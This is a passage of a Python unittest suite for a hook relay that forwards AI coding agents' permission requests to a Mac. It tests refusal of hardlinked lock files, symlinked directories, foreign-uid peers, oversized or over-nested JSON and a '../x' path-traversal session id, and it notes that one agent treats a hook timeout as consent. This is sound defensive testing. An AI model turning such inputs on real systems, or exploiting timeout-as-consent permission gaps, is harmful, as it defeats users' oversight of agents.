# dozen copies of these tests running that is seconds, and what it has to be
# told from takes far longer: a hold lasts HOLD_SECONDS, and a sink that is
# blocked stays so for BLOCKED_SECONDS.
AT_ONCE = 10
BLOCKED_SECONDS = 60


class EventSink(object):
    """Collects what a relay sends its Mac, from any thread.

    Works as an emit callable for HookRelay, which hands it lines, and as a
    stdout stream for main.
    While `gate` is an unset Event, every emit blocks on it, which proves an
    answer reached the client before anything was forwarded.
    """

    def __init__(self):
        self.events = []
        self.cond = threading.Condition()
        self.gate = None
        self.partial = ""

    def __call__(self, line):
        gate = self.gate
        if gate is not None:
            gate.wait(BLOCKED_SECONDS)
        with self.cond:
            self.events.append(json.loads(line))
            self.cond.notify_all()

    def write(self, text):
        with self.cond:
            self.partial += text
            while "\n" in self.partial:
                line, self.partial = self.partial.split("\n", 1)
                if line.strip():
                    self.events.append(json.loads(line))
            self.cond.notify_all()

    def flush(self):
        pass

    def wait_for(self, predicate, timeout=AT_ONCE):
        with self.cond:
            self.cond.wait_for(
                lambda: any(predicate(e) for e in self.events), timeout)
            for event in self.events:
                if predicate(event):
                    return event
        return None

    def matching(self, predicate):
        with self.cond:
            return [e for e in self.events if predicate(e)]


class FakeClock(object):
    """A monotonic clock a test moves by hand, from any thread."""

    def __init__(self):
        self.now = 1000.0
        self.lock = threading.Lock()

    def __call__(self):
        with self.lock:
            return self.now

    def advance(self, seconds):
        with self.lock:
            self.now += seconds


class ThreadClock(object):
    """Processor time as a test deals it out: `spend` is what the calling
    thread has just used. Stands in for helper.thread_seconds."""

    def __init__(self):
        self.local = threading.local()

    def __call__(self):
        return getattr(self.local, "seconds", 0.0)

    def spend(self, seconds):
        self.local.seconds = self() + seconds


class Rests(object):
    """Stands in for a hub's `stopped`: each wait moves the relay's clock on
    by as much and is over at once, so that what a home is made to wait for
    is tested without waiting."""

    def __init__(self, clock):
        self.clock = clock

    def wait(self, seconds):
        self.clock.advance(seconds)
        return False

    def set(self):
        pass


def is_hook(path):
    return lambda e: e.get("event") == "hook" and e.get("path") == path


def is_resolved(rid):
    return lambda e: e.get("event") == "hook_resolved" and e.get("rid") == rid


def nested(opening, closing, depth):
    return opening * depth + b"1" + closing * depth


# JSON to python and not to the Mac: numbers no double holds, an integer
# past what its parser takes, and nesting past its limit, the last of them
# read by python and too deep for it to write.
UNREADABLE_ON_MAC = (b"NaN", b"-Infinity", b"1e999", b"9" * 200, nested(b"[", b"]", 300),
                     nested(b'{"x":', b"}", 300), nested(b'{"x":', b"}", 700))
READABLE_ON_MAC = (b"1.7976931348623157e+308", b"-" + b"9" * 90, b"true", b"null",
                   nested(b"[", b"]", 200), nested(b'{"x":', b"}", 200))


def everything_written(relay, sink):
    """Waits until every request `relay` has taken is served and every event
    that came of it is written, by sending one more behind them all, and
    returns the events without it."""
    servers = [server for hub in relay.hubs.values() for server in hub.servers]
    marker = {"event": "marker", "home": "/marker", "rid": os.urandom(8).hex()}
    if not (wait_until(lambda: not any(server.active for server in servers))
            and wait_until(lambda: relay.waiting == 0) and relay.emit(marker)
            and sink.wait_for(lambda e: e == marker)):
        raise AssertionError("the relay did not come to rest")
    return sink.matching(lambda e: e.get("event") != "marker")


def wait_until(predicate, timeout=AT_ONCE):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate():
            return True
        time.sleep(0.01)
    return predicate()


def post_hook(home, event, body=None, account=None, raw=None):
    """Opens a hook request the way the bridge's curl does, and returns the
    socket with the request sent, so a test can decide when to read."""
    deadline = time.monotonic() + 5
    while True:
        client = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        client.settimeout(5)
        try:
            client.connect(os.path.join(home, ".swarmbar", "hook.sock"))
            break
        except ConnectionRefusedError:
            # It is there from its bind on, and refuses until it listens.
            client.close()
            if time.monotonic() > deadline:
                raise
            time.sleep(0.01)
    data = raw if raw is not None else json.dumps(body or {}).encode("utf-8")
    head = ("POST /hook/%s HTTP/1.1\r\nHost: swarmbar\r\n"
            "Content-Type: application/json\r\nContent-Length: %d\r\n"
            % (event, len(data)))
    if account is not None:
        head += "X-Claude-Account: %s\r\n" % account
    client.sendall(head.encode("ascii") + b"\r\n" + data)
    return client


def read_response(client, timeout=AT_ONCE):
    """(status line, headers, parsed body) by Content-Length, so it never
    waits for the server to close; or None when the connection closed with
    no response at all."""
    client.settimeout(timeout)
    data = b""
    while b"\r\n\r\n" not in data:
        chunk = client.recv(65536)
        if not chunk:
            return None if not data else ("partial", {}, None)
        data += chunk
    head, rest = data.split(b"\r\n\r\n", 1)
    lines = head.decode("latin-1").split("\r\n")
    headers = {}
    for line in lines[1:]:
        name, _, value = line.partition(":")
        headers[name.strip().lower()] = value.strip()
    length = int(headers.get("content-length", "0"))
    while len(rest) < length:
        chunk = client.recv(65536)
        if not chunk:
            break
        rest += chunk
    return lines[0], headers, json.loads(rest[:length].decode("utf-8"))


def answered_within(client, seconds):
    readable, _, _ = select.select([client], [], [], seconds)
    return bool(readable)


def connection_dropped(client, timeout=AT_ONCE):
    """True when the server closed the connection without a byte of answer."""
    client.settimeout(timeout)
    try:
        return client.recv(65536) == b""
    except ConnectionResetError:
        return True


class HookRelayTests(unittest.TestCase):
    """The per-user hook socket, the broker and the Grok interlock.

    Each test runs real servers in-process on a temp home under /tmp (macOS
    caps a socket path near 104 bytes) and replaces peer_chain, so no real
    process is ever inspected.
    """

    DECISION = {"hookSpecificOutput": {"hookEventName": "PermissionRequest",
                                       "decision": {"behavior": "allow"}}}
    NOBODY = {"ok": False, "error": "no request here is waiting for that answer"}

    def setUp(self):
        self.home = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbh-"))
        self.bridge_dir = os.path.join(self.home, ".swarmbar")
        os.makedirs(self.bridge_dir)
        open(os.path.join(self.bridge_dir, "swarmbar-remote-hook.sh"), "w").close()
        self.sock_path = os.path.join(self.bridge_dir, "hook.sock")
        self.peer = ["curl", "bash", "claude"]
        self.agent = None
        self.patches = [
            mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home}),
            mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.05),
            mock.patch.object(helper, "SERVE_POLL_SECONDS", 0.05),
            mock.patch.object(helper, "HOLD_POLL_SECONDS", 0.05),
            mock.patch.object(helper, "peer_chain", side_effect=self.fake_peer),
            mock.patch.object(helper, "peer_agent", side_effect=lambda sock: self.agent),
            # The agent is taken as this home's owner's. HomeAgentTests
            # covers the check itself.
            mock.patch.object(helper, "home_agent",
                              side_effect=lambda agent, uid: self.owned(agent, uid)),
            mock.patch.object(helper, "peer_uid", side_effect=lambda sock: os.getuid(),
                              create=True),
            mock.patch.object(helper, "agent_processes", return_value=[]),
        ]
        self.addCleanup(shutil.rmtree, self.home, True)
        for patch in self.patches:
            patch.start()
            self.addCleanup(patch.stop)
        self.peer_mock = helper.peer_chain
        self.relays = []
        self.clients = []

    def tearDown(self):
        for client in self.clients:
            client.close()
        for relay in self.relays:
            relay.close()

    def owned(self, agent, uid):
        self.agent_owner = uid
        return helper.valid_agent(agent) if self.agent_owned else None

    agent_owned = True
    agent_owner = None

    def fake_peer(self, sock):
        if isinstance(self.peer, Exception):
            raise self.peer
        return list(self.peer)

    def relay(self, sink=None, clock=None):
        sink = sink if sink is not None else EventSink()
        relay = helper.HookRelay(emit=sink, clock=clock)
        self.relays.append(relay)
        relay.refresh()
        return relay, sink

    def post(self, event, body=None, **kwargs):
        client = post_hook(self.home, event, body, **kwargs)
        self.clients.append(client)
        return client

    def hub(self, relay):
        return relay.hubs[self.home]

    def test_overlong_peer_names_never_reach_the_mac(self):
        # A process's argv0 is its own user's to choose, and every event
        # line the Mac takes must stay under its 4 MB ceiling.
        self.peer = ["curl", "é" * 600000, "bash", "claude"]
        relay, sink = self.relay()
        self.post("PermissionRequest", {"session_id": "s1"})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertEqual(event["peer"], ["curl", "bash", "claude"])
        self.assertIs(event["held"], True)

    def test_non_held_event_answers_immediately(self):
        relay, sink = self.relay()
        sink.gate = threading.Event()
        client = self.post("Stop", {"session_id": "s1"}, account="work")
        # The emit is blocked, so the answer cannot be waiting on the Mac.
        status, headers, body = read_response(client)
        self.assertEqual(status, "HTTP/1.1 200 OK")
        self.assertEqual(headers["content-type"], "application/json")
        self.assertEqual(body, {})
        sink.gate.set()
        event = sink.wait_for(is_hook("/hook/Stop"))
        self.assertIsNotNone(event)
        self.assertRegex(event["rid"], r"^[0-9a-f]{32}$")
        self.assertEqual(event["home"], self.home)
        self.assertEqual(event["account"], "work")
        self.assertEqual(event["peer"], [])
        self.assertEqual(event["body"], {"session_id": "s1"})
        self.assertIs(event["held"], False)
        self.assertIn("user", event)
        self.assertEqual(sink.matching(lambda e: e.get("event") == "hook_resolved"), [])

    def test_empty_account_header_is_null(self):
        relay, sink = self.relay()
        read_response(self.post("Stop", {}, account=""))
        self.assertIsNone(sink.wait_for(is_hook("/hook/Stop"))["account"])

    def test_claude_permission_is_held_until_reply(self):
        relay, sink = self.relay()
        client = self.post("PermissionRequest", {"session_id": "s1", "tool_name": "Bash"})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertIsNotNone(event)
        self.assertIs(event["held"], True)
        self.assertFalse(answered_within(client, 0.2))
        self.assertEqual(relay.handle_reply({"rid": event["rid"], "body": self.DECISION}),
                         {"ok": True})
        _, _, body = read_response(client)
        self.assertEqual(body, self.DECISION)
        self.assertIsNotNone(sink.wait_for(is_resolved(event["rid"])))

    def test_open_code_permission_is_held_whatever_the_peer(self):
        self.peer = []
        relay, sink = self.relay()
        client = self.post("OpenCodePermission", {"id": "per_1"})
        event = sink.wait_for(is_hook("/hook/OpenCodePermission"))
        self.assertFalse(answered_within(client, 0.2))
        relay.handle_reply({"rid": event["rid"], "body": {"reply": "once"}})
        self.assertEqual(read_response(client)[2], {"reply": "once"})

    def test_grok_peer_is_answered_immediately(self):
        # Grok 0.2.118 treats a hook timeout as consent, so a held Grok
        # request is an approved one. Grok nested inside a Claude session
        # is the case most likely to slip through, so it is pinned too.
        relay, sink = self.relay()
        for peer in (["curl", "bash", "grok"],
                     ["curl", "sh", "grok", "bash", "claude", "tmux: server"]):
            self.peer = peer
            sink.gate = threading.Event()
            client = self.post("PermissionRequest", {"session_id": "g1"})
            self.assertEqual(read_response(client)[2], {})
            sink.gate.set()
            event = sink.wait_for(lambda e: e.get("event") == "hook" and e["peer"] == peer)
            self.assertIsNotNone(event)
            self.assertIs(event["held"], False)
            self.assertEqual(sink.matching(is_resolved(event["rid"])), [])
            self.assertEqual(self.hub(relay).pending, {})

    def test_unknown_peer_is_answered_immediately(self):
        relay, sink = self.relay()
        for peer in ([], ["curl", "bash"], ["curl", "bash", "codex"],
                     ["curl", "bash", "Claude"], OSError("no peer")):
            self.peer = peer
            sink.gate = threading.Event()
            client = self.post("PermissionRequest", {"session_id": "u1"})
            self.assertEqual(read_response(client)[2], {}, peer)
            sink.gate.set()
        self.assertEqual(self.hub(relay).pending, {})

    def test_oversized_body_is_answered_and_not_forwarded(self):
        relay, sink = self.relay()
        raw = json.dumps({"marker": "big", "pad": "x" * helper.MAX_HOOK_BODY}).encode()
        self.assertEqual(read_response(self.post("PermissionRequest", raw=raw))[2], {})
        self.assertEqual(read_response(self.post("Stop", {"marker": "small"}))[2], {})
        self.assertIsNotNone(sink.wait_for(is_hook("/hook/Stop")))
        self.assertEqual(len(sink.matching(lambda e: e.get("event") == "hook")), 1)

    def test_hold_times_out_with_an_empty_answer(self):
        relay, sink = self.relay()
        with mock.patch.object(helper, "HOLD_SECONDS", 0.3):
            client = self.post("PermissionRequest", {"session_id": "s1"})
            event = sink.wait_for(is_hook("/hook/PermissionRequest"))
            self.assertEqual(read_response(client)[2], {})
            self.assertIsNotNone(sink.wait_for(is_resolved(event["rid"])))

    def test_client_that_leaves_resolves_the_hold(self):
        relay, sink = self.relay()
        client = self.post("PermissionRequest", {"session_id": "s1"})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        client.close()
        self.assertIsNotNone(sink.wait_for(is_resolved(event["rid"])))
        self.assertEqual(self.hub(relay).pending, {})

    def test_follower_receives_and_first_reply_wins(self):
        owner, owner_sink = self.relay()
        follower, follower_sink = self.relay()
        self.assertEqual(self.hub(owner).role, "owner")
        self.assertEqual(self.hub(follower).role, "follower")
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        client = self.post("PermissionRequest", {"session_id": "s1"})
        first = owner_sink.wait_for(is_hook("/hook/PermissionRequest"))
        relayed = follower_sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertIsNotNone(relayed)
        self.assertEqual(relayed, first)
        decision = {"hookSpecificOutput": {"decision": {"behavior": "deny"}}}
        self.assertEqual(follower.handle_reply({"rid": first["rid"], "body": decision}),
                         {"ok": True})
        self.assertEqual(read_response(client)[2], decision)
        # The slower Mac's answer arrives after the first one won, and that
        # Mac must not tell its user it was the one that counted.
        self.assertEqual(owner.handle_reply({"rid": first["rid"], "body": self.DECISION}),
                         self.NOBODY)
        self.assertIsNotNone(owner_sink.wait_for(is_resolved(first["rid"])))
        self.assertIsNotNone(follower_sink.wait_for(is_resolved(first["rid"])))

    def test_follower_takes_over_when_owner_exits(self):
        owner, owner_sink = self.relay()
        follower, follower_sink = self.relay()
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        held = self.post("PermissionRequest", {"session_id": "s1"})
        event = follower_sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertIsNotNone(event)
        owner.close()
        # The held request is lost: no decision, and the follower's Mac is
        # told so its row does not wait on a request nobody can answer.
        self.assertTrue(connection_dropped(held))
        self.assertIsNotNone(follower_sink.wait_for(is_resolved(event["rid"])))
        self.assertTrue(wait_until(lambda: self.hub(follower).role == "owner"))
        self.assertEqual(read_response(self.post("Stop", {"after": 1}))[2], {})
        self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/Stop")))
        self.assertEqual(owner_sink.matching(is_hook("/hook/Stop")), [])

    def test_stdin_eof_drops_held_request(self):
        read_fd, write_fd = os.pipe()
        stdin = os.fdopen(read_fd, "r")
        writer = os.fdopen(write_fd, "w")
        sink = EventSink()
        previous = helper._OUT
        thread = threading.Thread(target=helper.main, args=(stdin, sink))
        thread.start()
        try:
            self.assertTrue(wait_until(lambda: os.path.exists(self.sock_path)))
            client = self.post("PermissionRequest", {"session_id": "s1"})
            self.assertIsNotNone(sink.wait_for(is_hook("/hook/PermissionRequest")))
            writer.write(json.dumps({"id": 5, "cmd": "hook_reply", "rid": "elsewhere",
                                     "body": {}}) + "\n")
            writer.flush()
            self.assertEqual(sink.wait_for(lambda e: e.get("id") == 5),
                             dict(self.NOBODY, id=5))
            writer.close()
            thread.join(3)
            self.assertFalse(thread.is_alive())
            self.assertTrue(connection_dropped(client))
            self.assertFalse(os.path.exists(self.sock_path))
            # The lock is free for the next helper.
            import fcntl
            fd = os.open(os.path.join(self.bridge_dir, "hook.lock"), os.O_RDWR)
            try:
                fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            finally:
                os.close(fd)
        finally:
            if not writer.closed:
                writer.close()
            thread.join(3)
            stdin.close()
            helper._OUT = previous

    def test_snapshot_starts_servers_for_new_hook_homes(self):
        os.remove(os.path.join(self.bridge_dir, "swarmbar-remote-hook.sh"))
        read_fd, write_fd = os.pipe()
        stdin = os.fdopen(read_fd, "r")
        writer = os.fdopen(write_fd, "w")
        sink = EventSink()
        previous = helper._OUT
        thread = threading.Thread(target=helper.main, args=(stdin, sink))
        thread.start()
        try:
            writer.write(json.dumps({"id": 1, "cmd": "ping"}) + "\n")
            writer.flush()
            self.assertIsNotNone(sink.wait_for(lambda e: e.get("id") == 1))
            self.assertFalse(os.path.exists(self.sock_path))
            plugins = os.path.join(self.home, ".config", "opencode", "plugins")
            os.makedirs(plugins)
            open(os.path.join(plugins, "swarmbar-remote.js"), "w").close()
            writer.write(json.dumps({"id": 2, "cmd": "snapshot"}) + "\n")
            writer.flush()
            self.assertIsNotNone(sink.wait_for(lambda e: e.get("id") == 2))
            self.assertTrue(os.path.exists(self.sock_path))
        finally:
            writer.close()
            thread.join(3)
            stdin.close()
            helper._OUT = previous

    def test_socket_mode_is_600(self):
        relay, _ = self.relay()
        for name in ("hook.sock", "broker.sock"):
            info = os.lstat(os.path.join(self.bridge_dir, name))
            self.assertTrue(stat.S_ISSOCK(info.st_mode), name)
            self.assertEqual(stat.S_IMODE(info.st_mode), 0o600, name)
        self.assertEqual(stat.S_IMODE(os.lstat(self.bridge_dir).st_mode), 0o700)


    # Review round 1

    def hold_one(self, relay, sink, body=None):
        body = body or {"session_id": "s1"}
        client = self.post("PermissionRequest", body)
        event = sink.wait_for(lambda e: is_hook("/hook/PermissionRequest")(e)
                              and e["body"] == body)
        self.assertIsNotNone(event)
        return client, event

    def test_step_child_setup_serves_and_follows(self):
        # As root each home step runs in a child started as the owner. Run
        # as an ordinary user here the child keeps this uid, but the child
        # and the descriptors passed back are the real thing.
        with mock.patch.object(helper, "STEP_CHILD", True):
            owner, owner_sink = self.relay()
            follower, follower_sink = self.relay()
            self.assertEqual(self.hub(owner).role, "owner")
            self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
            self.assertEqual(read_response(self.post("Stop", {"n": 1}))[2], {})
            client, event = self.hold_one(owner, owner_sink)
            self.assertIsNotNone(follower_sink.wait_for(is_hook("/hook/PermissionRequest")))
            follower.handle_reply({"rid": event["rid"], "body": self.DECISION})
            self.assertEqual(read_response(client)[2], self.DECISION)
            info = os.lstat(self.sock_path)
            self.assertEqual(stat.S_IMODE(info.st_mode), 0o600)

    def test_source_never_changes_ownership(self):
        with open(helper.__file__) as handle:
            source = handle.read()
        self.assertNotRegex(source, r"chown\s*\(")
        # A fork of a threaded process can deadlock in the child, and python
        # 3.12 warns about it on stderr, which the Mac reads as the failure.
        self.assertNotRegex(source, r"os\.fork\s*\(")

    def test_step_children_print_nothing(self):
        # The real script, twice, as owner and follower, with the step
        # children switched on as they are under root.
        env = dict(os.environ, SWARMBAR_HELPER_HOMES=self.home, SWARMBAR_HELPER_STEP_CHILD="1")
        script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        procs, sinks, readers = [], [], []
        try:
            for _ in range(2):
                proc = subprocess.Popen(
                    [sys.executable, script], env=env, stdin=subprocess.PIPE,
                    stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                sink = EventSink()
                reader = threading.Thread(
                    target=lambda p=proc, k=sink: [k.write(line.decode()) for line in p.stdout])
                reader.start()
                procs.append(proc)
                sinks.append(sink)
                readers.append(reader)
                self.assertTrue(wait_until(lambda: os.path.exists(self.sock_path), 20))
            # Posts until the follower, connected through its own step
            # child, has relayed one.
            deadline = time.monotonic() + 20
            while time.monotonic() < deadline and not sinks[1].matching(is_hook("/hook/Stop")):
                self.assertEqual(read_response(self.post("Stop", {}))[2], {})
                time.sleep(0.05)
            for sink in sinks:
                self.assertTrue(sink.matching(is_hook("/hook/Stop")))
            errors = []
            for proc in procs:
                proc.stdin.close()
                errors.append(proc.stderr.read())
                proc.wait(10)
        finally:
            for proc in procs:
                if proc.poll() is None:
                    proc.kill()
                    proc.wait()
            for reader in readers:
                reader.join(5)
            for proc in procs:
                proc.stdout.close()
                proc.stderr.close()
        self.assertEqual(errors, [b"", b""])

    def test_hardlinked_lock_is_refused_and_never_chowned(self):
        target = os.path.join(self.home, "someone-elses-file")
        with open(target, "w") as handle:
            handle.write("keep")
        os.link(target, os.path.join(self.bridge_dir, "hook.lock"))
        refuse = mock.Mock(side_effect=AssertionError("ownership changed"))
        for child in (False, True):
            with mock.patch.object(helper, "STEP_CHILD", child), \
                    mock.patch.object(os, "chown", refuse), \
                    mock.patch.object(os, "fchown", refuse), \
                    mock.patch.object(os, "lchown", refuse):
                relay = helper.HookRelay(emit=EventSink())
                self.relays.append(relay)
                warnings = relay.refresh()
            self.assertTrue(any("hook.lock" in w for w in warnings), warnings)
            self.assertFalse(os.path.exists(self.sock_path))
        refuse.assert_not_called()
        self.assertEqual(os.stat(target).st_nlink, 2)

    def test_symlinked_bridge_dir_is_refused(self):
        elsewhere = os.path.join(self.home, "elsewhere")
        os.rename(self.bridge_dir, elsewhere)
        os.symlink(elsewhere, self.bridge_dir)
        relay = helper.HookRelay(emit=EventSink())
        self.relays.append(relay)
        warnings = relay.refresh()
        self.assertEqual(len(warnings), 1, warnings)
        self.assertFalse(os.path.exists(os.path.join(elsewhere, "hook.sock")))
        self.assertFalse(os.path.exists(os.path.join(elsewhere, "hook.lock")))

    def test_bridge_dir_owned_by_another_uid_is_refused(self):
        real_fstat = os.fstat

        def fstat(fd):
            info = real_fstat(fd)
            if stat.S_ISDIR(info.st_mode):
                values = list(info)
                values[stat.ST_UID] = info.st_uid + 4242
                return os.stat_result(values)
            return info
        with mock.patch.object(os, "fstat", side_effect=fstat):
            relay = helper.HookRelay(emit=EventSink())
            self.relays.append(relay)
            warnings = relay.refresh()
        self.assertTrue(any("another owner" in w for w in warnings), warnings)
        self.assertFalse(os.path.exists(self.sock_path))

    def test_blocked_mac_never_stalls_requests_or_followers(self):
        gate = threading.Event()
        self.addCleanup(gate.set)
        blocked = EventSink()
        blocked.gate = gate
        owner, _ = self.relay(blocked)
        follower, follower_sink = self.relay()
        self.assertTrue(wait_until(lambda: self.hub(owner).follower_count() == 1))
        # The owner's stdout is stuck from the first event on.
        self.assertEqual(read_response(self.post("Stop", {"n": 1}))[2], {})
        client = self.post("PermissionRequest", {"session_id": "s1"})
        event = follower_sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertIsNotNone(event)
        self.assertEqual(read_response(self.post("Stop", {"n": 2}))[2], {})
        started = time.monotonic()
        self.assertEqual(owner.handle_reply({"rid": "unknown", "body": {}}), self.NOBODY)
        self.assertLess(time.monotonic() - started, AT_ONCE)
        follower.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def test_events_a_stuck_mac_cannot_take_are_dropped_and_counted(self):
        gate = threading.Event()
        self.addCleanup(gate.set)
        blocked = EventSink()
        blocked.gate = gate
        with mock.patch.object(helper, "EMIT_QUEUE_SIZE", 2):
            relay, _ = self.relay(blocked)
        for n in range(6):
            self.assertEqual(read_response(self.post("Stop", {"n": n}))[2], {})
        warnings = relay.refresh()
        self.assertTrue(any("dropped" in w for w in warnings), warnings)

    def put_grok(self, relative, text):
        path = os.path.join(self.home, ".grok", relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)

    def assert_answered_at_once(self, relay, sink, body):
        sink.gate = threading.Event()
        client = self.post("PermissionRequest", body)
        self.assertEqual(read_response(client)[2], {}, body)
        sink.gate.set()
        self.assertEqual(self.hub(relay).pending, {})

    def test_session_in_grok_active_sessions_is_never_held(self):
        relay, sink = self.relay()
        shapes = [
            ["g-bare"],
            [{"id": "g-id"}],
            [{"session_id": "g-snake"}],
            [{"sessionId": "g-camel"}],
            {"sessions": [{"sessionID": "g-upper"}]},
        ]
        for shape in shapes:
            self.put_grok("active_sessions.json", json.dumps(shape))
            sid = json.dumps(shape).split('"')[-2]
            self.assert_answered_at_once(relay, sink, {"session_id": sid})
        # A session the file does not name is still held.
        client, event = self.hold_one(relay, sink, {"session_id": "claude-1"})
        relay.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def test_unseen_hold_is_answered_at_once(self):
        # This helper's Mac cannot take the event and nobody follows, so no
        # one can answer: waiting out the hold would only stall the agent.
        gate = threading.Event()
        self.addCleanup(gate.set)
        blocked = EventSink()
        blocked.gate = gate
        with mock.patch.object(helper, "EMIT_QUEUE_SIZE", 1):
            relay, _ = self.relay(blocked)
        read_response(self.post("Stop", {"n": 1}))
        self.assertTrue(wait_until(lambda: relay.waiting == 0))
        read_response(self.post("Stop", {"n": 2}))
        self.assertTrue(wait_until(lambda: relay.waiting == 1))
        client = self.post("PermissionRequest", {"session_id": "s1"})
        self.assertEqual(read_response(client)[2], {})
        self.assertEqual(self.hub(relay).pending, {})

    def test_session_named_by_any_grok_session_entry_is_never_held(self):
        path = os.path.join(self.home, ".grok", "sessions", "cwd-x", "g-file")
        os.makedirs(os.path.dirname(path))
        open(path, "w").close()
        relay, sink = self.relay()
        self.assert_answered_at_once(relay, sink, {"session_id": "g-file"})

    def test_session_with_a_grok_session_dir_is_never_held(self):
        os.makedirs(os.path.join(self.home, ".grok", "sessions", "cwd-x", "g-dir"))
        relay, sink = self.relay()
        self.assert_answered_at_once(relay, sink, {"session_id": "g-dir"})
        self.assertIs(sink.wait_for(is_hook("/hook/PermissionRequest"))["held"], False)

    def test_unreadable_or_missing_session_id_is_never_held(self):
        relay, sink = self.relay()
        for body in ({}, {"session_id": 7}, {"session_id": "../x"}, {"session_id": ""}):
            self.assert_answered_at_once(relay, sink, body)
        self.put_grok("active_sessions.json", "{not json")
        self.assert_answered_at_once(relay, sink, {"session_id": "s1"})

    def test_nearest_agent_must_be_claude(self):
        relay, sink = self.relay()
        for peer in (["curl", "bash", "kimi", "bash", "claude"],
                     ["curl", "bash", "codex", "zsh", "claude"]):
            self.peer = peer
            self.assert_answered_at_once(relay, sink, {"session_id": "s1"})

    def test_kimi_permission_names_the_process_that_asked(self):
        # A remote Kimi row is answered only into the process its own hook
        # came from, never one found by directory.
        relay, sink = self.relay()
        self.peer = ["curl", "sh", "kimi-code", "bash", "tmux: server"]
        self.agent = {"pid": 4242, "name": "kimi-code", "start": "12345"}
        client = self.post("PermissionRequest", {"session_id": "session_k1"})
        self.assertEqual(read_response(client)[2], {})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertEqual(event["agent"], self.agent)
        self.assertIs(event["held"], False)
        # Only as this home's owner's process.
        self.assertEqual(self.agent_owner, self.hub(relay).uid)

    def test_kimi_permission_drops_an_agent_of_another_user(self):
        # find_016mzuMYya7ZeBd9XHGFMMit: a process this helper cannot see
        # running as the home's owner is never named to the Mac.
        relay, sink = self.relay()
        self.peer = ["curl", "sh", "kimi-code", "bash", "tmux: server"]
        self.agent = {"pid": 4242, "name": "kimi-code", "start": "12345"}
        self.agent_owned = False
        client = self.post("PermissionRequest", {"session_id": "session_k1"})
        self.assertEqual(read_response(client)[2], {})
        self.assertIsNone(sink.wait_for(is_hook("/hook/PermissionRequest"))["agent"])

    def test_only_a_kimi_permission_looks_up_its_agent(self):
        relay, sink = self.relay()
        self.agent = {"pid": 4242, "name": "kimi-code", "start": "12345"}
        client = self.post("PermissionRequest", {"session_id": "s1"})
        event = sink.wait_for(is_hook("/hook/PermissionRequest"))
        relay.handle_reply({"rid": event["rid"], "body": {}})
        read_response(client)
        self.assertIsNone(event.get("agent"))
        self.peer = ["curl", "sh", "kimi"]
        read_response(self.post("Stop", {"session_id": "session_k1"}))
        self.assertIsNone(sink.wait_for(is_hook("/hook/Stop")).get("agent"))

    def test_slow_peer_lookup_is_answered_empty(self):
        # In time for Grok, which takes a hook of about 3 seconds for consent.
        self.assertLessEqual(helper.DECIDE_SECONDS, 2)
        release = threading.Event()
        self.addCleanup(release.set)
        self.peer_mock.side_effect = lambda sock: (release.wait(BLOCKED_SECONDS), ["curl", "bash", "claude"])[1]
        relay, sink = self.relay()
        client = self.post("PermissionRequest", {"session_id": "s1"})
        self.assertEqual(read_response(client)[2], {})
        self.assertEqual(sink.wait_for(is_hook("/hook/PermissionRequest"))["peer"], [])

    def test_only_permission_requests_look_up_the_peer(self):
        relay, sink = self.relay()
        for event in ("Stop", "PreToolUse", "Notification", "OpenCodePermission"):
            if event == "OpenCodePermission":
                client = self.post(event, {"id": "per_1"})
                held = sink.wait_for(is_hook("/hook/" + event))
                relay.handle_reply({"rid": held["rid"], "body": {}})
            else:
                client = self.post(event, {"session_id": "s1"})
            read_response(client)
        self.peer_mock.assert_not_called()

    def test_broker_peer_of_another_uid_is_turned_away(self):
        with mock.patch.object(helper, "peer_uid", return_value=os.getuid() + 4242):
            owner, _ = self.relay()
            follower, follower_sink = self.relay()
            time.sleep(0.3)
            self.assertEqual(self.hub(owner).follower_count(), 0)

    def test_new_follower_gets_open_holds_replayed(self):
        owner, owner_sink = self.relay()
        client, event = self.hold_one(owner, owner_sink)
        follower, follower_sink = self.relay()
        replayed = follower_sink.wait_for(is_hook("/hook/PermissionRequest"))
        self.assertEqual(replayed, event)
        self.assertIs(replayed["held"], True)
        follower.handle_reply({"rid": event["rid"], "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)
        self.assertIsNotNone(follower_sink.wait_for(is_resolved(event["rid"])))

    def test_a_held_request_is_not_kept_parsed(self):
        # It may wait for minutes, 32 of them for each home, and nested lists
        # take thirty times the room parsed that they do as text.
        relay, sink = self.relay()
        mark = "mark-%s" % os.urandom(8).hex()
        client, event = self.hold_one(relay, sink, {"session_id": "s1", "x": [mark]})
        self.assertEqual(event["body"]["x"], [mark])
        rid = event["rid"]
        # What the test itself has of it.
        del event
        sink.events.clear()
        self.assertTrue(wait_until(lambda: not any(
            type(each) is list and each == [mark] for each in gc.get_objects())))
        # A follower that comes now is told all the same.
        _, late = self.relay()
        self.assertEqual(late.wait_for(is_hook("/hook/PermissionRequest"))["body"]["x"], [mark])
        relay.handle_reply({"rid": rid, "body": self.DECISION})
        self.assertEqual(read_response(client)[2], self.DECISION)

    def drop_followers(self, owner):
        hub = self.hub(owner)
        with hub.lock:
            conns = list(hub.followers)
        for conn in conns:
            helper.drop_connection(conn)

    def test_dropped_follower_keeps_rows_still_held(self):
        owner, owner_sink = self.relay()
        follower, follower_sink = self.relay()
